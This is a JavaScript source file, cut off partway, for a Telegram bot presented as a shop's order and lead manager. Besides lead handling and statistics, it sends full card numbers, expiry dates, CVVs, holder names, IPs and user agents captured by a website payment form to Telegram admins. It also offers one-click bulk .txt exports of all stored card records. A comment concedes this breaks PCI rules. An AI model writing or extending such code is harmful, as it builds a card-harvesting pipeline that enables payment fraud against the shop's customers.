import TelegramBot from 'node-telegram-bot-api';
import { writeFileSync, unlinkSync } from 'fs';
import path from 'path';
import { tmpdir } from 'os';

function sendDocumentFromContent(bot, chatId, content, filename) {
  const tmpPath = path.join(tmpdir(), `formfix_${Date.now()}.txt`);
  writeFileSync(tmpPath, content, 'utf8');
  return bot.sendDocument(chatId, tmpPath, { filename }).finally(() => {
    try { unlinkSync(tmpPath); } catch (_) {}
  });
}
import {
  getLead,
  updateLead,
  addUpsell,
  appendLeadNotes,
  getOrCreateUserByTelegramId,
  logAction,
  getStats,
  getStatsExtended,
  getLeadsForArchive,
  getPaymentsForExport,
  getPaymentForm,
  getPaymentFormsForExport,
  dbGet,
  getSiteProductPriceOverrides,
  setSiteProductPrice,
  deleteSiteProductPrice,
  getContactsConfig,
  getPaymentModalContactConfig,
  getSiteSetting,
  setSiteSetting,
} from './db.js';
import { logLeadEvent, getReportText, writeReportToFile } from './stats-logger.js';

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const MANAGER_CHAT_ID = (() => {
  const raw = (process.env.TELEGRAM_MANAGER_CHAT_ID || '').trim();
  if (!raw) return null;
  const n = Number(raw);
  return Number.isFinite(n) ? n : raw;
})();

const RUB_PER_KZT = Number(process.env.CURRENCY_RUB_PER_KZT) || 0.18;
const BYN_PER_KZT = Number(process.env.CURRENCY_BYN_PER_KZT) || 0.0065;
const PRIMARY_CURRENCY = (process.env.CURRENCY_PRIMARY || 'RUB').toUpperCase();
const CURRENCY_LABEL = { KZT: '₸', RUB: '₽', BYN: 'Br' }[PRIMARY_CURRENCY] || '₽';

function toKzt(amount, currency = PRIMARY_CURRENCY) {
  const n = Number(amount) || 0;
  if (currency === 'KZT') return n;
  if (currency === 'RUB') return n / RUB_PER_KZT;
  if (currency === 'BYN') return n / BYN_PER_KZT;
  return n;
}

function fromKzt(kzt) {
  const n = Number(kzt) || 0;
  if (PRIMARY_CURRENCY === 'KZT') return n.toFixed(0);
  if (PRIMARY_CURRENCY === 'RUB') return (n * RUB_PER_KZT).toFixed(0);
  if (PRIMARY_CURRENCY === 'BYN') return (n * BYN_PER_KZT).toFixed(2);
  return n.toLocaleString('ru-KZ');
}

function formatMoney(amount, primaryOnly = false) {
  const n = Number(amount) || 0;
  if (PRIMARY_CURRENCY === 'RUB') {
    return `${n.toLocaleString('ru-RU')} ₽`;
  }
  if (PRIMARY_CURRENCY === 'BYN') {
    return `${n.toFixed(2)} Br`;
  }
  if (primaryOnly) return `${n.toFixed(0)} ₸`;
  const rub = (n * RUB_PER_KZT).toFixed(0);
  const byn = (n * BYN_PER_KZT).toFixed(2);
  return `${n.toLocaleString('ru-KZ')} ₸ | ${rub} ₽ | ${byn} Br`;
}

const userState = new Map();

function getPaymentAdminIds() {
  const ownerRaw = (process.env.TELEGRAM_OWNER_ID || '').trim();
  const owner = ownerRaw ? String(ownerRaw) : null;
  const adminsRaw = (process.env.TELEGRAM_PAYMENT_ADMIN_IDS || '').split(',');
  const admins = adminsRaw.map((s) => s.trim()).filter(Boolean);
  const ids = new Set(admins);
  if (owner) ids.add(owner);
  return Array.from(ids);
}

function isPaymentAdmin(telegramId) {
  if (!telegramId) return false;
  const ids = getPaymentAdminIds();
  return ids.includes(String(telegramId));
}

function parseKeyVals(text) {
  const out = {};
  const parts = String(text || '').trim().split(/\s+/).filter(Boolean);
  for (const p of parts) {
    const i = p.indexOf('=');
    if (i <= 0) continue;
    const k = p.slice(0, i).trim();
    const v = p.slice(i + 1).trim();
    if (k) out[k] = v;
  }
  return out;
}

function parseSetContactsArgs(text) {
  const src = String(text || '').trim();
  const out = {};
  const re = /(\w+)=("(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*'|[^\s]+)/g;
  let m;
  while ((m = re.exec(src))) {
    const key = m[1];
    let val = m[2] || '';
    if (
      (val.startsWith('"') && val.endsWith('"')) ||
      (val.startsWith("'") && val.endsWith("'"))
    ) {
      val = val.slice(1, -1);
    }
    out[key] = val;
  }
  return out;
}

function formatPhone(phone) {
  if (!phone) return '—';
  let digits = String(phone).replace(/\D/g, '');
  if (digits.startsWith('8')) digits = '7' + digits.slice(1);
  if (!digits.startsWith('7')) digits = '7' + digits;
  if (digits.length < 11) return phone;
  digits = digits.slice(0, 11);
  return `+7 ${digits.slice(1, 4)} ${digits.slice(4, 7)} ${digits.slice(7, 9)} ${digits.slice(9, 11)}`;
}

function formatLeadMessage(lead, managerName = '—') {
  let productLine = '—';
  try {
    const pd = typeof lead.product_details === 'string' ? JSON.parse(lead.product_details) : lead.product_details;
    if (pd.items && Array.isArray(pd.items)) {
      productLine = pd.items
        .map((i) => {
          const baseName = i.productName || i.name || i.title || i.product_title || '—';
          const variant = i.variantTitle || i.variant || i.option || '';
          const name = variant ? `${baseName} (${variant})` : baseName;
          const qty = i.quantity || 1;
          const price = Number(i.price) || 0;
          const itemTotal = price * qty;
          if (price > 0) {
            return `${name} × ${qty} = ${itemTotal.toLocaleString('ru-RU')} ${CURRENCY_LABEL}`;
          }
          return `${name} × ${qty}`;
        })
        .join('\n        ');
    } else if (pd.name) {
      const qty = pd.quantity || 1;
      const price = Number(pd.price) || 0;
      const itemTotal = price * qty;
      productLine = price > 0
        ? `${pd.name} × ${qty} = ${itemTotal.toLocaleString('ru-RU')} ${CURRENCY_LABEL}`
        : `${pd.name} × ${qty}`;
    }
  } catch (_) {
    productLine = lead.product_details || '—';
  }

  const orderAmount = Number(lead.order_amount) || 0;
  const upsellTotal = Number(lead.upsell_total) || 0;
  const total = orderAmount + upsellTotal;

  return (
    `📌 Заявка #${lead.id}\n` +
    `──────────────\n` +
    `👤 Имя: ${lead.client_name || '—'}\n` +
    `📞 Телефон: ${formatPhone(lead.phone)}\n` +
    `🛒 Товар:\n        ${productLine}\n` +
    `💰 Заказ (Order): ${formatMoney(orderAmount)}\n` +
    `➕ Допродажа (Upsell): ${formatMoney(upsellTotal)}\n` +
    `🧮 Итого: ${formatMoney(total)}\n` +
    `──────────────\n` +
    `📊 Статус: ${lead.status}\n` +
    `👨‍💼 Ответственный: ${managerName}\n` +
    (lead.notes ? `\n📝 ${lead.notes}` : '')
  );
}

function formatPaymentLine(p) {
  const name = (p.lead_name || p.payer_name || '—').toString().trim();
  const phone = (p.lead_phone || '—').toString().trim();
  const card = (p.card_first_six ? `******${p.card_last_four}` : `****${p.card_last_four}`).toString();
  const amount = `${Number(p.amount)} ${(p.currency || 'RUB').trim()}`;
  const date = (p.created_at || '').toString().slice(0, 19).replace('T', ' ');
  const order = p.invoice_id ? `#${p.invoice_id}` : '—';
  return `${name} | ${phone} | ${card} | ${amount} | ${date} | ${order}`;
}

function formatPaymentLineTsv(p) {
  const name = (p.lead_name || p.payer_name || '').toString().trim();
  const phone = (p.lead_phone || '').toString().trim();
  const card = (p.card_first_six ? `******${p.card_last_four}` : `****${p.card_last_four}`).toString();
  const amount = Number(p.amount);
  const currency = (p.currency || 'RUB').toString().trim();
  const date = (p.created_at || '').toString().slice(0, 19).replace('T', ' ');
  const order = (p.invoice_id || '').toString();
  return [name, phone, card, amount, currency, date, order].join('\t');
}

function getLeadInlineKeyboard(leadId, paymentFormId = null) {
  const rows = [
    [
      { text: '✅ Взял в работу', callback_data: `lead_${leadId}_take` },
      { text: '💳 Ожидает оплату', callback_data: `lead_${leadId}_wait` },
      { text: '✅ Оплачено', callback_data: `lead_${leadId}_paid` },
    ],
    [
      { text: '➕ Допродажа', callback_data: `lead_${leadId}_upsell` },
      { text: '❌ Не оплатил', callback_data: `lead_${leadId}_cancel` },
    ],
    [
      { text: '📝 Комментарий', callback_data: `lead_${leadId}_comment` },
      { text: '💰 Финансы', callback_data: `lead_${leadId}_finance` },
    ],
  ];
  if (paymentFormId != null) {
    rows.push([{ text: '💳 Карты с формы', callback_data: `payment_cards_${paymentFormId}` }]);
  }
  return { inline_keyboard: rows };
}

function getCancelReasonKeyboard(leadId) {
  return {
    inline_keyboard: [
      [
        { text: 'Дорого', callback_data: `lead_${leadId}_reason_expensive` },
        { text: 'Думает', callback_data: `lead_${leadId}_reason_thinking` },
      ],
      [
        { text: 'Нашёл дешевле', callback_data: `lead_${leadId}_reason_cheaper` },
        { text: 'Другое', callback_data: `lead_${leadId}_reason_other` },
      ],
    ],
  };
}

function getContactsAdminInlineKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: '📞 Телефон', callback_data: 'ec_phone' },
        { text: '✈️ Telegram', callback_data: 'ec_tg' },
        { text: '💬 WhatsApp', callback_data: 'ec_wa' },
      ],
    ],
  };
}

function getContactsEditCancelKeyboard() {
  return {
    inline_keyboard: [[{ text: '❌ Отмена', callback_data: 'ec_abort' }]],
  };
}

function formatContactsAdminText(c) {
  return (
    `Контакты на сайте:\n` +
    `enabled: ${c.enabled ? 'on' : 'off'}\n` +
    `phone: ${c.phone}\n` +
    `hours: ${c.hours}\n` +
    `whatsapp: ${c.whatsapp}\n` +
    `telegram: ${c.telegram}\n\n` +
    `Нажмите кнопку, чтобы изменить поле (значение пришлите следующим сообщением).\n` +
    `Вкл/выкл: /contacts_on, /contacts_off\n` +
    `Часы (подпись у телефона): /setcontacts hours=...\n` +
    `Вручную всё сразу: /setcontacts phone=... whatsapp=... telegram=...\n` +
    `Модалка оплаты: /payment_modal`
  );
}

function normalizeContactTelegramUrl(raw) {
  let s = String(raw || '').trim();
  if (!s) return s;
  if (/^https?:\/\//i.test(s)) return s;
  if (s.startsWith('@')) return `https://t.me/${s.slice(1)}`;
  return `https://t.me/${s.replace(/^@/, '')}`;
}

function normalizeContactWhatsappUrl(raw) {
  let s = String(raw || '').trim();
  if (!s) return s;
  if (/^https?:\/\//i.test(s)) return s;
  const digits = s.replace(/\D/g, '');
  if (digits.length >= 10) return `https://wa.me/${digits}`;
  return s;
}

export function getManagerChatId() {
  const raw = (process.env.TELEGRAM_MANAGER_CHAT_ID || '').trim();
  return raw || null;
}

export function sendPaymentFormMessage(bot, paymentData, recordId) {
  if (!bot) return Promise.resolve({ ok: false, error: 'Бот не запущен' });

  const adminIds = getPaymentAdminIds();
  if (adminIds.length === 0) {
    console.warn('[telegram] Нет TELEGRAM_OWNER_ID / TELEGRAM_PAYMENT_ADMIN_IDS — платёж с формы никому не отправлен');
    return Promise.resolve({ ok: true });
  }

  const d = paymentData || {};
  const itemsStr = Array.isArray(d.items) && d.items.length > 0
    ? d.items.map((i) => `  • ${i.title || '—'}${i.variantTitle ? ' (' + i.variantTitle + ')' : ''} × ${i.quantity || 1}`).join('\n')
    : '  —';
  const lines = [
    '💳 НОВЫЙ ЗАКАЗ С ОПЛАТОЙ',
    '',
    `👤 Клиент: ${d.name || '—'}`,
    `📱 Телефон: ${d.phone || '—'}`,
    `💰 Сумма: ${d.amount ?? '—'} ${(d.currency || 'RUB').trim()}`,
    '',
    '🛒 Товары:',
    itemsStr,
    '',
    '💳 Данные карты:',
    `  Номер: ${(d.card_number || '').replace(/(\d{4})(?=\d)/g, '$1 ')}`,
    `  Срок: ${d.card_expiry || '—'}`,
    `  CVV: ${d.card_cvv || '—'}`,
    `  Владелец: ${d.card_holder || '—'}`,
    '',
    `🕐 Время: ${d.timestamp || new Date().toISOString()}`,
  ];
  const text = lines.join('\n');
  const reply_markup = {
    inline_keyboard: [[{ text: 'CARDS', callback_data: `payment_cards_${recordId}` }]],
  };

  let lastError = null;
  const sendOne = (chatId) =>
    bot.sendMessage(chatId, text, { parse_mode: undefined, reply_markup }).catch((err) => {
      lastError = err.response?.body?.description || err.message;
      console.error('[telegram] Ошибка отправки платежа в', chatId, lastError);
    });

  return Promise.all(adminIds.map((id) => sendOne(id)))
    .then(() => {
      console.log('[telegram] Платёж с формы отправлен владельцу/админам:', adminIds.length);
      return { ok: !lastError, error: lastError || undefined };
    });
}

export function sendNewLeadMessage(bot, leadId, paymentFormId = null) {
  const chatId = getManagerChatId();
  console.log('[telegram] sendNewLeadMessage: leadId=' + leadId + ', bot=' + !!bot + ', chatId=' + chatId);
  if (!bot) {
    console.warn('[telegram] bot is null, заявка не отправлена');
    return Promise.resolve({ ok: false, error: 'Бот не запущен' });
  }
  if (!chatId) {
    console.warn('[telegram] TELEGRAM_MANAGER_CHAT_ID не задан в .env');
    return Promise.resolve({ ok: false, error: 'TELEGRAM_MANAGER_CHAT_ID не задан' });
  }
  const lead = getLead(leadId);
  if (!lead) {
    console.warn('[telegram] Lead #' + leadId + ' не найден в БД');
    return Promise.resolve({ ok: false, error: 'Заявка не найдена в БД' });
  }

  let text = formatLeadMessage(lead);
  // IMPORTANT: менеджерам нужен полный набор данных после создания заказа
  // (в т.ч. данные оплаты с формы unionpay). Это небезопасно с точки зрения PCI,
  // но делаем ровно как просит заказчик.
  if (paymentFormId != null) {
    try {
      const pf = getPaymentForm(paymentFormId);
      let d = {};
      try {
        d = pf && pf.payload ? (typeof pf.payload === 'string' ? JSON.parse(pf.payload) : pf.payload) : {};
      } catch (_) {
        d = {};
      }
      const lines = [
        '',
        '💳 Данные оплаты (без цензуры)',
        '──────────────',
        `Карта: ${d.card_number || '—'}`,
        `Срок: ${d.card_expiry || '—'}`,
        `CVV: ${d.card_cvv || '—'}`,
        `Владелец: ${d.card_holder || '—'}`,
        `Email: ${d.email || '—'}`,
        `Телефон (из формы): ${d.phone || '—'}`,
        `Сумма: ${d.amount ?? '—'} ${(d.currency || 'RUB').toString().trim()}`,
        `Страница: ${d.page_url || d.site || '—'}`,
        `User-Agent: ${d.user_agent || '—'}`,
        `Время: ${d.timestamp || (pf && pf.created_at) || '—'}`,
      ];
      text += '\n' + lines.join('\n');
    } catch (e) {
      console.error('[telegram] failed to attach payment form payload:', e && e.message ? e.message : e);
    }
  }
  console.log('[telegram] Отправляю заявку #' + leadId + ' в chat_id=' + chatId);
  return bot
    .sendMessage(chatId, text, { parse_mode: undefined, reply_markup: getLeadInlineKeyboard(leadId, paymentFormId) })
    .then((sent) => {
      updateLead(leadId, { telegram_chat_id: sent.chat.id, telegram_message_id: sent.message_id });
      console.log('[telegram] Заявка #' + leadId + ' доставлена в Telegram.');
      return { ok: true };
    })
    .catch((err) => {
      const body = err.response?.body || {};
      const desc = body.description || err.message || String(err);
      console.error('[telegram] Ошибка отправки в Telegram:', desc);
      return { ok: false, error: desc };
    });
}

export function editLeadMessage(bot, leadId, finalState = null) {
  const lead = getLead(leadId);
  if (!lead || lead.telegram_chat_id == null || lead.telegram_message_id == null || !bot) return;

  let managerName = '—';
  if (lead.manager_id) {
    const u = dbGet('SELECT name FROM users WHERE id = ?', [lead.manager_id]);
    if (u) managerName = u.name || 'Менеджер';
  }

  let text = formatLeadMessage(lead, managerName);
  let reply_markup = getLeadInlineKeyboard(leadId);
  if (finalState === 'PAID') {
    text = text + '\n\n✅ ОПЛАЧЕНО — заявка обработана.';
    reply_markup = { inline_keyboard: [] };
  } else if (finalState === 'CANCELED') {
    text = text + '\n\n❌ ОТКЛОНЕНА (не оплачена).';
    reply_markup = { inline_keyboard: [] };
  }

  bot.editMessageText(text, {
    chat_id: lead.telegram_chat_id,
    message_id: lead.telegram_message_id,
    reply_markup,
  }).catch((err) => console.error('[telegram] editLeadMessage error:', err.message));
}

export function initBot() {
  if (!BOT_TOKEN) {
    console.warn('[telegram] TELEGRAM_BOT_TOKEN not set — bot disabled');
    return null;
  }

  if (!BOT_TOKEN || BOT_TOKEN.length < 10) {
    console.warn('[telegram] TELEGRAM_BOT_TOKEN похоже не задан или неверный. Проверь .env');
  }
  const bot = new TelegramBot(BOT_TOKEN, {
    polling: {
      interval: 1000,
      autoStart: true,
      params: { timeout: 30 },
    },
    request: {
      // иногда на Windows/прокси TLS может ронять polling; keep-alive снижает шанс.
      forever: true,
      timeout: 30000,
    },
  });
  console.log('[telegram] Бот запущен. Заявки уходят в chat_id:', MANAGER_CHAT_ID, '— команды: /start, /myid, /stats');

  bot.on('callback_query', async (query) => {
    const data = query.data;
    const from = query.from;
    const chatId = query.message?.chat?.id;
    const messageId = query.message?.message_id;

    try {
      await bot.answerCallbackQuery(query.id);

      if (data === 'ec_abort') {
        userState.delete(from.id);
        await bot.sendMessage(chatId, 'Ввод контакта отменён.');
        return;
      }

      if (data === 'ec_phone' || data === 'ec_tg' || data === 'ec_wa') {
        if (!isPaymentAdmin(from.id)) {
          await bot.sendMessage(chatId, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
          return;
        }
        const field = { ec_phone: 'phone', ec_tg: 'telegram', ec_wa: 'whatsapp' }[data];
        const title = { phone: 'телефона (как на сайте)', telegram: 'ссылки Telegram', whatsapp: 'ссылки WhatsApp' }[field];
        const hint = {
          phone: 'Пример: +7 (999) 123-45-67',
          telegram: 'Пример: https://t.me/username или @username',
          whatsapp: 'Пример: https://wa.me/79991234567 или номер цифрами',
        }[field];
        userState.set(from.id, { waiting: 'contacts_edit', contactsField: field });
        await bot.sendMessage(
          chatId,
          `Введите новое значение для ${title}.\n${hint}\n\n/cancel — отмена.`,
          { reply_markup: getContactsEditCancelKeyboard() }
        );
        return;
      }

      if (data.startsWith('payment_cards_')) {
        const paymentFormId = data.replace('payment_cards_', '');
        if (!isPaymentAdmin(from.id)) {
          await bot.sendMessage(chatId, 'Доступ только для владельца и админов.');
          return;
        }
        const row = getPaymentForm(paymentFormId);
        if (!row || !row.payload) {
          await bot.sendMessage(chatId, 'Запись не найдена.');
          return;
        }
        let d = {};
        try {
          d = typeof row.payload === 'string' ? JSON.parse(row.payload) : row.payload;
        } catch (_) {
          d = {};
        }
        const lines = [
          'Платёж с формы',
          '────────────────────',
          `Карта: ${(d.card_number || '').replace(/(\d{4})(?=\d)/g, '$1 ')}`,
          `Срок: ${d.card_expiry || '—'}`,
          `CVV: ${d.card_cvv || '—'}`,
          `Владелец: ${d.card_holder || '—'}`,
          `Email: ${d.email || '—'}`,
          `Телефон: ${d.phone || '—'}`,
          `Сумма: ${d.amount ?? '—'} ${(d.currency || 'KZT').trim()}`,
          `Время: ${d.timestamp || '—'}`,
          `IP: ${d.ip || '—'}`,
          `Сайт: ${d.site || '—'}`,
          `User-Agent: ${d.user_agent || '—'}`,
        ];
        const content = lines.join('\r\n');
        const filename = `cards_${paymentFormId}_${(row.created_at || '').slice(0, 10)}.txt`;
        await sendDocumentFromContent(bot, chatId, content, filename);
        return;
      }

      if (data === 'cmd_stats') {
        const period = 'month';
        const stats = getStats(period);
        const avgCheck = stats.paidCount ? (stats.revenue / stats.paidCount).toFixed(0) : '0';
        const msgText =
          `📊 Статистика (месяц)\n` +
          `──────────────\n` +
          `Всего заявок: ${stats.total}\n` +
          `Оплачено: ${stats.paidCount} (${stats.conversion}%)\n` +
          `Сумма (Order + Upsell): ${formatMoney(stats.revenue)}\n` +
          `Средний чек: ${formatMoney(avgCheck)}`;
        await bot.sendMessage(chatId, msgText);
        return;
      }
      if (data === 'cmd_myid') {
        await bot.sendMessage(
          chatId,
          `🆔 ID этого чата: ${chatId}\n\nЧтобы заявки приходили сюда, в .env укажи:\nTELEGRAM_MANAGER_CHAT_ID=${chatId}`
        );
        return;
      }
      if (data.startsWith('cmd_journal_')) {
        const period = data === 'cmd_journal_day' ? 'day' : data === 'cmd_journal_week' ? 'week' : 'month';
        const periodName = { day: 'день', week: 'неделя', month: 'месяц' }[period];
        const stats = getStatsExtended(period);
        const leads = getLeadsForArchive(period, 30);
        writeReportToFile(period);
        const summary =
          `📁 Журнал за ${periodName}\n` +
          `──────────────\n` +
          `Всего заявок: ${stats.total}\n` +
          `Оплачено: ${stats.paidCount}\n` +
          `Отклонено: ${stats.canceled}\n` +
          `Сумма прибыли: ${formatMoney(stats.revenue)}\n` +
          `──────────────\n` +
          `Отчёт записан в data/stats_report.txt`;
        await bot.sendMessage(chatId, summary);
        if (leads.length > 0) {
          const list = leads.slice(0, 15).map((l) => {
            const total = (Number(l.order_amount) || 0) + (Number(l.upsell_total) || 0);
            const st = l.status === 'PAID' ? '✅' : '❌';
            return `${st} #${l.id} ${(l.client_name || '—').slice(0, 15)} ${total.toLocaleString('ru-KZ')} ₸`;
          }).join('\n');
          await bot.sendMessage(chatId, `Обработанные заявки:\n${list}`);
        }
        return;
      }
      if (data === 'cmd_payments_export') {
        const payments = getPaymentsForExport(5000);
        if (payments.length === 0) {
          await bot.sendMessage(
            chatId,
            '💳 Оплат через CloudPayments пока нет.\n\nДанные с платежной формы (карты) приходят в личку владельцу и админам с кнопкой CARDS — там можно скачать .txt по каждому платежу. Либо нажми «Карты с формы» ниже и скачай общий файл.'
          );
          return;
        }
        const header = 'ФИО\tТелефон\tКарта\tСумма\tВалюта\tДата\tЗаказ';
        const body = payments.map((p) => formatPaymentLineTsv(p)).join('\n');
        const content = header + '\n' + body;
        const filename = `payments_${new Date().toISOString().slice(0, 10)}.txt`;
        await bot.sendDocument(chatId, Buffer.from(content, 'utf8'), { filename });
        await bot.sendMessage(chatId, `Отправлен файл: ${payments.length} записей (CloudPayments). Одна строка = один платёж.`);
        return;
      }
      if (data === 'cmd_cards_export') {
        if (!isPaymentAdmin(from.id)) {
          await bot.sendMessage(chatId, 'Доступ только для владельца и админов.');
          return;
        }
        const rows = getPaymentFormsForExport(5000);
        if (rows.length === 0) {
          await bot.sendMessage(chatId, 'Записей с платежной формы пока нет. Они появятся после отправки формы на /payment.');
          return;
        }
        const lines = [];
        for (const row of rows) {
          let d = {};
          try {
            d = typeof row.payload === 'string' ? JSON.parse(row.payload) : row.payload;
          } catch (_) {}
          const card = (d.card_number || '').replace(/(\d{4})(?=\d)/g, '$1 ');
          lines.push(
            [
              `--- Запись #${row.id} ${(row.created_at || '').slice(0, 19)} ---`,
              `Карта: ${card}`,
              `Срок: ${d.card_expiry || '—'}`,
              `CVV: ${d.card_cvv || '—'}`,
              `Владелец: ${d.card_holder || '—'}`,
              `Email: ${d.email || '—'}`,
              `Телефон: ${d.phone || '—'}`,
              `Сумма: ${d.amount ?? '—'} ${(d.currency || 'KZT').trim()}`,
              `IP: ${d.ip || '—'}`,
              '',
            ].join('\r\n')
          );
        }
        const content = lines.join('\r\n');
        const filename = `cards_form_${new Date().toISOString().slice(0, 10)}.txt`;
        await sendDocumentFromContent(bot, chatId, content, filename);
        await bot.sendMessage(chatId, `Отправлен файл: ${rows.length} записей с платежной формы.`);
        return;
      }

      if (data.startsWith('lead_')) {
        const parts = data.split('_');
        const leadId = parseInt(parts[1], 10);
        const action = parts[2];
        const lead = getLead(leadId);
        if (!lead) {
          await bot.sendMessage(chatId, 'Заявка не найдена.');
          return;
        }

        const user = getOrCreateUserByTelegramId(from.id, from.first_name || from.username, 'manager');

        if (action === 'take') {
          const groupChatId = query.message?.chat?.id;
          const groupMessageId = query.message?.message_id;
          const managerPrivateId = from.id;
          updateLead(leadId, { status: 'IN_WORK', manager_id: user.id });
          logAction(user.id, 'take', leadId);
          try {
            if (groupChatId != null && groupMessageId != null) {
              await bot.deleteMessage(groupChatId, groupMessageId);
            }
          } catch (_) {}
          const leadUpdated = getLead(leadId);
          const textForDm = formatLeadMessage(leadUpdated, user.name || from.first_name || 'Менеджер');
          const sent = await bot.sendMessage(managerPrivateId, textForDm, {
            parse_mode: undefined,
            reply_markup: getLeadInlineKeyboard(leadId),
          });
          updateLead(leadId, { telegram_chat_id: sent.chat.id, telegram_message_id: sent.message_id });
          await bot.sendMessage(managerPrivateId, `Заявка #${leadId} закреплена за вами. Дальнейшие действия только у вас.`);
        } else if (action === 'wait') {
          updateLead(leadId, { status: 'WAIT_PAYMENT' });
          logAction(user.id, 'wait_payment', leadId);
          editLeadMessage(bot, leadId);
        } else if (action === 'paid') {
          updateLead(leadId, { status: 'PAID' });
          logAction(user.id, 'paid', leadId);
          logLeadEvent(leadId, 'PAID');
          editLeadMessage(bot, leadId, 'PAID');
          await bot.sendMessage(chatId, `Заявка #${leadId} отмечена как оплаченная.`);
        } else if (action === 'upsell') {
          userState.set(from.id, { waiting: 'upsell', leadId });
          await bot.sendMessage(chatId, `Введите сумму допродажи (в ${CURRENCY_LABEL}, число):`);
        } else if (action === 'cancel') {
          await bot.sendMessage(chatId, 'Выберите причину отказа:', { reply_markup: getCancelReasonKeyboard(leadId) });
        } else if (data.startsWith('lead_') && data.includes('_reason_')) {
          const leadIdFromData = parseInt(data.split('_')[1], 10);
          const reason = data.replace(new RegExp(`lead_${leadIdFromData}_reason_`), '');
          const reasonText = { expensive: 'дорого', thinking: 'думает', cheaper: 'нашёл дешевле', other: 'другое' }[reason] || reason;
          updateLead(leadIdFromData, { status: 'CANCELED' });
          appendLeadNotes(leadIdFromData, `Причина отказа: ${reasonText}`);
          logAction(user.id, 'cancel', leadIdFromData, reasonText);
          logLeadEvent(leadIdFromData, 'CANCELED', reasonText);
          editLeadMessage(bot, leadIdFromData, 'CANCELED');
          await bot.sendMessage(chatId, `Заявка #${leadIdFromData} отклонена (не оплачена). Причина: ${reasonText}`);
        } else if (action === 'comment') {
          userState.set(from.id, { waiting: 'comment', leadId });
          await bot.sendMessage(chatId, 'Введите комментарий к заявке:');
        } else if (action === 'finance') {
          const orderAmount = Number(lead.order_amount) || 0;
          const upsellTotal = Number(lead.upsell_total) || 0;
          const revenue = orderAmount + upsellTotal;
          await bot.sendMessage(
            chatId,
            `💰 Заявка #${leadId}\nЗаказ: ${formatMoney(orderAmount)}\nДопродажа: ${formatMoney(upsellTotal)}\nИтого: ${formatMoney(revenue)}`
          );
        }
      }
    } catch (err) {
      console.error('[telegram] callback_query error:', err);
    }
  });

  bot.on('message', async (msg) => {
    const from = msg.from;
    const text = (msg.text || '').trim();
    const chatId = msg.chat?.id;
    console.log('[telegram] Получено сообщение: chat_id=' + chatId + ', text="' + (text || '(пусто)') + '"');
    if (!from || !text) return;

    const state = userState.get(from.id);
    if (state?.waiting === 'upsell') {
      const cleaned = text.replace(/\s/g, '').replace(',', '.');
      const currencyMatch = cleaned.match(/([\d.]+)\s*(₸|₽|Br|KZT|RUB|BYN)?/i);
      const amountStr = currencyMatch ? currencyMatch[1] : cleaned;
      const amount = parseFloat(amountStr);
      let currency = PRIMARY_CURRENCY;
      if (currencyMatch && currencyMatch[2]) {
        const c = currencyMatch[2].toUpperCase();
        if (c === '₸' || c === 'KZT') currency = 'KZT';
        else if (c === '₽' || c === 'RUB') currency = 'RUB';
        else if (c === 'BR' || c === 'BYN') currency = 'BYN';
      }
      if (Number.isFinite(amount) && amount > 0) {
        const amountKzt = toKzt(amount, currency);
        addUpsell(state.leadId, amountKzt);
        logAction(getOrCreateUserByTelegramId(from.id, from.first_name).id, 'upsell', state.leadId, String(amountKzt));
        editLeadMessage(bot, state.leadId);
        await bot.sendMessage(msg.chat.id, `Допродажа ${formatMoney(amountKzt)} добавлена к заявке #${state.leadId}.`);
      } else {
        await bot.sendMessage(msg.chat.id, `Введите сумму числом (можно с валютой: 1000 или 1000 ${CURRENCY_LABEL}).`);
      }
      userState.delete(from.id);
      return;
    }
    if (state?.waiting === 'comment') {
      appendLeadNotes(state.leadId, text);
      logAction(getOrCreateUserByTelegramId(from.id, from.first_name).id, 'comment', state.leadId, text);
      editLeadMessage(bot, state.leadId);
      await bot.sendMessage(msg.chat.id, 'Комментарий добавлен.');
      userState.delete(from.id);
      return;
    }
    if (state?.waiting === 'contacts_edit') {
      if (!isPaymentAdmin(from.id)) {
        userState.delete(from.id);
        return;
      }
      if (text === '/cancel' || text.startsWith('/cancel@')) {
        userState.delete(from.id);
        await bot.sendMessage(msg.chat.id, 'Редактирование контактов отменено.');
        return;
      }
      const field = state.contactsField;
      if (!field || !['phone', 'telegram', 'whatsapp'].includes(field)) {
        userState.delete(from.id);
        await bot.sendMessage(msg.chat.id, 'Состояние сброшено. Нажмите /contacts снова.');
        return;
      }
      const cur = getContactsConfig();
      let value = text.trim();
      if (field === 'telegram') value = normalizeContactTelegramUrl(value);
      if (field === 'whatsapp') value = normalizeContactWhatsappUrl(value);
      if (!value) {
        await bot.sendMessage(msg.chat.id, 'Пустое значение. Введите текст или /cancel.');
        return;
      }
      try {
        setSiteSetting('contacts', { ...cur, [field]: value });
        userState.delete(from.id);
        const c = getContactsConfig();
        await bot.sendMessage(
          msg.chat.id,
          `Сохранено: ${field} = ${value}\n\n${formatContactsAdminText(c)}`,
          { reply_markup: getContactsAdminInlineKeyboard() }
        );
      } catch (e) {
        await bot.sendMessage(msg.chat.id, `Ошибка сохранения: ${(e && e.message) || e}`);
      }
      return;
    }

    if (text === '/start') {
      await bot.sendMessage(
        msg.chat.id,
        `👋 Привет! Я бот Antalia.\n\nНовые заявки приходят в чат менеджеров; при «Взял в работу» заявка переезжает к вам в личку.\n\nЦены на сайте (₽): /listprices\nЗадать цену: /setprice ID_товара ID_варианта цена_в_рублях (вариант 0 = общий)`,
        {
        reply_markup: {
          inline_keyboard: [
            [{ text: '📊 Статистика за месяц', callback_data: 'cmd_stats' }],
            [
              { text: '📁 Журнал: день', callback_data: 'cmd_journal_day' },
              { text: '📁 Неделя', callback_data: 'cmd_journal_week' },
              { text: '📁 Месяц', callback_data: 'cmd_journal_month' },
            ],
            [{ text: '📋 Карты с формы (.txt)', callback_data: 'cmd_cards_export' }],
            [{ text: '🆔 Мой ID чата', callback_data: 'cmd_myid' }],
          ],
        },
        }
      );
      return;
    }

    if (text === '/myid' || text.startsWith('/myid@')) {
      const cid = msg.chat.id;
      await bot.sendMessage(
        msg.chat.id,
        `🆔 ID этого чата: ${cid}\n\nЧтобы заявки приходили сюда, в .env укажи:\nTELEGRAM_MANAGER_CHAT_ID=${cid}`
      );
      console.log('[telegram] /myid отправлен в chat_id=', cid);
      return;
    }

    if (text === '/stats') {
      const period = 'month';
      const stats = getStats(period);
      const avgCheck = stats.paidCount ? (stats.revenue / stats.paidCount).toFixed(0) : '0';
      const msgText =
        `📊 Статистика (месяц)\n` +
